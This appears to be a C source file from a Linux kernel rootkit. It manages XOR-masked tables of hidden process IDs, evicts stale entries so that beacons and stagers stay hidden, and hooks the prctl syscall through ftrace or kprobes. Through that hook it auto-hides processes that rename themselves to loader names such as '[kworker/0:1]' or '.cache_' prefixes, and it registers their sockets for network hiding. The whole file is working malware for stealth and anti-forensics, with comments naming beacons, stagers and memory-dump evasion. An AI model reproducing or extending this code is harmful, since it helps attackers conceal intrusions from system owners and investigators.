#include "../include/core.h"
#include "../include/hidden_pids.h"
#include "../include/selfdefense.h"
#include "../include/hiding_directory_def.h"
#include "../include/audit.h"
#include <uapi/linux/prctl.h>

int child_pids[MAX_HIDDEN_PIDS*128];
int hidden_pids[MAX_HIDDEN_PIDS];
u64 hidden_start_times[MAX_HIDDEN_PIDS];
u64 child_start_times[MAX_CHILD_PIDS];
int hidden_count = 0;
int child_count = 0;
static DEFINE_SPINLOCK(hidden_pids_lock);
/* A memory dump must not hand over a plaintext pid list that points at our
 * hidden tasks. Store the tables XOR-masked with a per-boot random pad; every
 * writer/reader goes through these accessors. */
static u32 nch_pid_pad;
notrace void nch_pid_mask_init(void)
{
    u32 m = 0;
    get_random_bytes(&m, sizeof(m));
    if (!m)
        m = 0x9e3779b9u;
    WRITE_ONCE(nch_pid_pad, m);
}
static notrace int nch_enc_pid(int pid)
{
    return pid ^ (int)READ_ONCE(nch_pid_pad);
}
static notrace void nch_set_pid(int idx, int pid)
{
    WRITE_ONCE(hidden_pids[idx], nch_enc_pid(pid));
}
static notrace int nch_get_pid(int idx)
{
    return nch_enc_pid(READ_ONCE(hidden_pids[idx]));
}
static notrace int nch_get_cpid(int idx)
{
    return READ_ONCE(child_pids[idx]) ^ (int)READ_ONCE(nch_pid_pad);
}
static notrace u64 pid_start_time(const struct task_struct *t);
static notrace void child_prune_locked(void);

notrace int nch_hidden_pid_at(int idx)
{
    if (idx < 0 || idx >= MAX_HIDDEN_PIDS)
        return -1;
    return nch_get_pid(idx);
}
notrace int nch_child_pid_at(int idx)
{
    if (idx < 0 || idx >= MAX_CHILD_PIDS)
        return -1;
    return nch_get_cpid(idx);
}
notrace int hidden_pid_count(void)
{
    unsigned long flags;
    int count;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    count = hidden_count;
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return count;
}

notrace int child_pid_count(void)
{
    unsigned long flags;
    int count;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    count = child_count;
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return count;
}

/* U6 fix: count only PIDs that are still alive. The arrays keep dead
 * entries forever (no eviction), so raw counts over-report and skew the
 * sysinfo reconciliation oracle. */
notrace int hidden_live_count(void)
{
    unsigned long flags;
    int i, j, live = 0;

    rcu_read_lock();
    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < hidden_count; i++) {
        struct task_struct *t;
        struct task_struct *l;
        bool in_child = false;
        int hp = nch_get_pid(i);

        if (hp <= 0)
            continue;
        t = pid_task(find_vpid(hp), PIDTYPE_PID);
        if (!t)
            continue;
        l = rcu_dereference(t->group_leader);
        if (l)
            t = l;
        /* PID reuse must not resurrect a dead table slot: match start time
         * exactly like hidden_prune_locked/child_prune_locked. */
        if (!hidden_start_times[i] ||
            pid_start_time(t) != hidden_start_times[i])
            continue;
        /* task_newtask records the child in both tables; count it once. */
        for (j = 0; j < child_count; j++) {
            if (nch_get_cpid(j) == hp &&
                child_start_times[j] == hidden_start_times[i]) {
                in_child = true;
                break;
            }
        }
        if (!in_child)
            live++;
    }
    for (i = 0; i < child_count; i++) {
        struct task_struct *t;
        struct task_struct *l;
        int cp = nch_get_cpid(i);

        if (cp <= 0)
            continue;
        t = pid_task(find_vpid(cp), PIDTYPE_PID);
        if (!t)
            continue;
        l = rcu_dereference(t->group_leader);
        if (l)
            t = l;
        if (!child_start_times[i] ||
            pid_start_time(t) != child_start_times[i])
            continue;
        live++;
    }
    spin_unlock_irqrestore(&hidden_pids_lock, flags);
    rcu_read_unlock();

    return live;
}

notrace int hidden_pids_snapshot(int *dst, int max_entries)
{
    unsigned long flags;
    int n, i;

    if (!dst || max_entries <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    n = hidden_count;
    if (n > MAX_HIDDEN_PIDS)
        n = MAX_HIDDEN_PIDS;
    if (n > max_entries)
        n = max_entries;
    for (i = 0; i < n; i++)
        dst[i] = nch_get_pid(i);
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return n;
}

notrace int child_pids_snapshot(int *dst, int max_entries)
{
    return child_pids_snapshot_range(0, dst, max_entries);
}

notrace int child_pids_snapshot_range(int start, int *dst, int max_entries)
{
    unsigned long flags;
    int n, i;

    if (!dst || max_entries <= 0 || start < 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    n = child_count;
    if (n > MAX_CHILD_PIDS)
        n = MAX_CHILD_PIDS;
    if (start >= n) {
        spin_unlock_irqrestore(&hidden_pids_lock, flags);
        return 0;
    }
    n -= start;
    if (n > max_entries)
        n = max_entries;
    for (i = 0; i < n; i++)
        dst[i] = nch_get_cpid(start + i);
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return n;
}

notrace void add_child_pid(int pid) {
    unsigned long flags;
    int i;
    struct task_struct *task;
    struct task_struct *leader;
    u64 start_time_ns = 0;
    bool added = false;

    if (pid <= 0)
        return;

    rcu_read_lock();
    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task) {
        leader = rcu_dereference(task->group_leader);
        if (!leader)
            leader = task;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,17,0)
        start_time_ns = leader->start_time;
#else
        {
            struct timespec st = leader->start_time;
            start_time_ns = (u64)st.tv_sec * NSEC_PER_SEC + st.tv_nsec;
        }
#endif
    }
    rcu_read_unlock();

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < child_count; i++) {
        if (nch_get_cpid(i) == pid) {
            if (start_time_ns)
                child_start_times[i] = start_time_ns;
            goto out;
        }
    }

    if (child_count >= MAX_HIDDEN_PIDS * 128)
        child_prune_locked();
    if (child_count < MAX_HIDDEN_PIDS*128) {
        WRITE_ONCE(child_pids[child_count], pid ^ (int)READ_ONCE(nch_pid_pad)); child_count++;
        child_start_times[child_count - 1] = start_time_ns;
        added = true;
    }
out:
    spin_unlock_irqrestore(&hidden_pids_lock, flags);
    if (added)
        nch_bump_socket_scan_gen();
}

static notrace void child_prune_locked(void)
{
    int i, w = 0;

    for (i = 0; i < child_count; i++) {
        struct task_struct *t;
        bool keep;

        rcu_read_lock();
        t = pid_task(find_vpid(nch_get_cpid(i)), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
        }
        keep = t && child_start_times[i] &&
               pid_start_time(t) == child_start_times[i];
        rcu_read_unlock();
        if (keep) {
            WRITE_ONCE(child_pids[w], READ_ONCE(child_pids[i]));
            child_start_times[w] = child_start_times[i];
            w++;
        }
    }
    child_count = w;
}

notrace int is_child_pid(int pid) {
    unsigned long flags;
    int i;
    int found = 0;
    u64 st = 0;

    if (pid <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < child_count; i++) {
         if (nch_get_cpid(i) == pid) {
             found = 1;
             st = child_start_times[i];
             break;
         }
    }
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    if (found && st) {
        struct task_struct *t;

        rcu_read_lock();
        t = pid_task(find_vpid(pid), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
            if (pid_start_time(t) != st)
                found = 0;
        }
        rcu_read_unlock();
    }
    return found;
}

/* Start-time capture with the <3.17 timespec split (mirrors add_hidden_pid). */
static notrace u64 pid_start_time(const struct task_struct *t)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,17,0)
    return t->start_time;
#else
    return (u64)t->start_time.tv_sec * NSEC_PER_SEC + t->start_time.tv_nsec;
#endif
}

/* Evict dead or PID-reused entries. Called with hidden_pids_lock held and
 * only when the table is full, so a long-lived beacon cannot silently stop
 * hiding new stagers once 128 slots are consumed. */
static notrace void hidden_prune_locked(void)
{
    int i, w = 0;

    for (i = 0; i < hidden_count; i++) {
        struct task_struct *t;
        bool keep;
        rcu_read_lock();
        t = pid_task(find_vpid(nch_get_pid(i)), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
        }
        keep = t && hidden_start_times[i] &&
               pid_start_time(t) == hidden_start_times[i];
        rcu_read_unlock();
        if (keep) {
            nch_set_pid(w, nch_get_pid(i));
            hidden_start_times[w] = hidden_start_times[i];
            w++;
        }
    }
    hidden_count = w;
}

notrace void add_hidden_pid(int pid) {
    unsigned long flags;
    int i;
    struct task_struct *task;
    struct task_struct *leader;
    struct task_struct *task_ref = NULL;
    u64 start_time_ns = 0;
    bool added = false;

    if (pid <= 0)
        return;

    rcu_read_lock();
    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task) {
        leader = rcu_dereference(task->group_leader);
        if (!leader)
            leader = task;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,17,0)
        /* >=3.17 (all mainline targets 4.4/5.4/5.10/5.15/6.x):
         * start_time changed from struct timespec to u64 monotonic ns
         * in mainline commit 5048f0e (v3.17). Direct access is safe
         * inside rcu_read_lock(). No READ_ONCE needed (rcu barriers). */
        start_time_ns = leader->start_time;
#else
        /* <3.17: RHEL7/CentOS7 3.10.0 — start_time is still struct
         * timespec (RHEL7 did not backport the 3.17 u64 migration). */
        {
            struct timespec st = leader->start_time;
            start_time_ns = (u64)st.tv_sec * NSEC_PER_SEC + st.tv_nsec;
        }
#endif
        get_task_struct(task);
        task_ref = task;
    }
    rcu_read_unlock();

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < hidden_count; i++) {
         if (nch_get_pid(i) == pid) {
             if (start_time_ns)
                 hidden_start_times[i] = start_time_ns;
             goto out;
         }
    }
    if (hidden_count >= MAX_HIDDEN_PIDS)
        hidden_prune_locked();
    if (hidden_count < MAX_HIDDEN_PIDS) {
        nch_set_pid(hidden_count, pid);
        hidden_count++;
        hidden_start_times[hidden_count - 1] = start_time_ns;
        added = true;
    }
out:
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    if (added)
        nch_bump_socket_scan_gen();

    if (task_ref) {
        sd_register_hidden_task(task_ref);
        put_task_struct(task_ref);
    }
}

notrace int is_hidden_pid(int pid) {
    unsigned long flags;
    int i;
    int found = 0;
    u64 st = 0;

    if (pid <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < hidden_count; i++) {
         if (nch_get_pid(i) == pid) {
             found = 1;
             st = hidden_start_times[i];
             break;
         }
    }
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    if (found && st) {
        struct task_struct *t;

        rcu_read_lock();
        t = pid_task(find_vpid(pid), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
            if (pid_start_time(t) != st)
                found = 0;  /* pid reused by a different process */
        }
        rcu_read_unlock();
    }
    return found;
}

notrace int pid_is_thread(int tid) {
    struct task_struct *task;
    int tgid = 0;

    if (tid <= 0)
        return 0;

    rcu_read_lock();
    task = pid_task(find_vpid(tid), PIDTYPE_PID);
    if (task)
        tgid = task->tgid;
    rcu_read_unlock();

    if (tgid == 0 || tgid == tid)
        return 0;

    return is_hidden_pid(tgid) || is_child_pid(tgid);
}

/* v8.13 (HP-1): PR_SET_NAME auto-hide. A process that RENAMES ITSELF to a
 * hidden pattern (prctl(PR_SET_NAME)) is announcing the signature the
 * whole hiding layer keys on — hide it the same way the audit path does
 * for .cache_* comms (audit.c add_hidden_pid). Only the explicit rename
 * triggers: an exec'd binary that merely happens to be called "jira"
 * never calls prctl and stays visible, so this is not a mass-hide of
 * unrelated user processes. The rename itself still succeeds — the
 * process just disappears from every pid-filtered view from that point.
 *
 * Both backends observe only (never deny): the ftrace hook calls the
 * original after recording; the kprobe pre_handler returns 0
 * (passthrough). */
static notrace bool nch_prctl_name_hidden(const char *name)
{
    int i;

    if (!name || !name[0])
        return false;
    /* Loader signature: same rule as the audit exit path (audit.c). */
    if (strncmp(name, ".cache_", 7) == 0)
        return true;
    /* The embedded loader renames itself to the kworker-masquerade comm
     * "[kworker/0:1]" (icmp.c PROC_NAME). Register it at PR_SET_NAME as a
     * fallback when the exec tracepoint does not fire on legacy kernels. */
    if (strcmp(name, "[kworker/0:1]") == 0)
        return true;
    for (i = 0; nch_patterns[i] != NULL; i++) {
        if (strstr(name, nch_patterns[i]) != NULL)
            return true;
    }
    return false;
}

static notrace void nch_prctl_record_current(void)
{
    add_hidden_pid(current->pid);
    add_hidden_pid(current->tgid);
    /* Register this task's socket inodes right away so the
     * packet/raw/icmp/netlink/SCM_RIGHTS inode filters cover the new
     * hidden process immediately (scan_hidden_process_sockets normally
     * only runs on the next audit message). Force bypasses the read-path
     * throttle because this is the hide-time transition. */
    nch_scan_hidden_process_sockets_force();
}

/* Originals live outside the tier guard: the kprobe tier's HOOK table
 * rows still reference them (NULL original = observe-only, see
 * hook_helper.h). */
static asmlinkage long (*orig_prctl)(const struct pt_regs *);
static asmlinkage long (*orig_prctl32)(const struct pt_regs *);

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static notrace noinline long nch_prctl_common(const struct pt_regs *regs,
                            asmlinkage long (*orig)(const struct pt_regs *))
{
    char __user *uname;
    char name[TASK_COMM_LEN];

    if ((int)regs->di == PR_SET_NAME) {
        /* prctl(option, arg2, ...): the name pointer is syscall arg #2
         * = regs->si, not regs->dx (arg3, normally 0 — reading it made
         * copy_from_user fail with EFAULT and the hook never recorded
         * anything). The ia32 remap already lands arg2 in m.si, so one
         * read serves both entry points. */
        uname = (char __user *)regs->si;
        if (uname && !copy_from_user(name, uname, sizeof(name))) {
            name[sizeof(name) - 1] = '\0';
            if (nch_prctl_name_hidden(name))
                nch_prctl_record_current();
        }
    }
    return orig(regs);
}

static notrace asmlinkage long hooked_prctl(const struct pt_regs *regs)
{
    return nch_prctl_common(regs, orig_prctl);
}

/* ia32 prctl(option=bx, arg2=cx, arg3=dx): remap onto the shared
 * di/si/dx argument layout (same pattern as hooked_inet_bind32). */
static notrace asmlinkage long hooked_prctl32(const struct pt_regs *regs)
{
    struct pt_regs m = *regs;

    m.di = regs->bx;
    m.si = regs->cx;
    m.dx = regs->dx;
    return nch_prctl_common(&m, orig_prctl32);
}
#else
/* <4.17 kprobe tier: observe-only pre_handler; 0 = passthrough. */
static notrace int hook_prctl_kp(struct pt_regs *regs)
{
    char __user *uname;
    char name[TASK_COMM_LEN];

    if ((int)regs->di == PR_SET_NAME) {
        /* Same arg #2 = regs->si as the ftrace backend. */
        uname = (char __user *)regs->si;
        if (uname && !copy_from_user(name, uname, sizeof(name))) {
            name[sizeof(name) - 1] = '\0';
            if (nch_prctl_name_hidden(name))
                nch_prctl_record_current();
        }
    }
    return 0;
}

static notrace int hook_prctl_kp32(struct pt_regs *regs)
{
    /* nch_resolve_310 maps BOTH hook names to the same native
     * sys_prctl on <4.17 (no __ia32_ wrapper exists there), so this
     * pre_handler sees the native entry's pt_regs: option=di,
     * name=si. The ftrace tier's bx/cx remap belongs to the int $0x80
     * entry and would read garbage registers here. */
    return hook_prctl_kp(regs);
}
#endif

static struct ftrace_hook nch_prctl_hooks[] = {
    HOOK("__x64_sys_prctl",
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
         hooked_prctl,
#else
         hook_prctl_kp,
#endif
         &orig_prctl),
    HOOK("__ia32_sys_prctl",
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
         hooked_prctl32,
#else
         hook_prctl_kp32,
#endif
         &orig_prctl32),
};

notrace int nch_prctl_hide_init(void)
{
    return fh_install_hooks_optional(nch_prctl_hooks,
                                     ARRAY_SIZE(nch_prctl_hooks));
}

notrace void nch_prctl_hide_exit(void)
{
    fh_remove_hooks(nch_prctl_hooks, ARRAY_SIZE(nch_prctl_hooks));
}
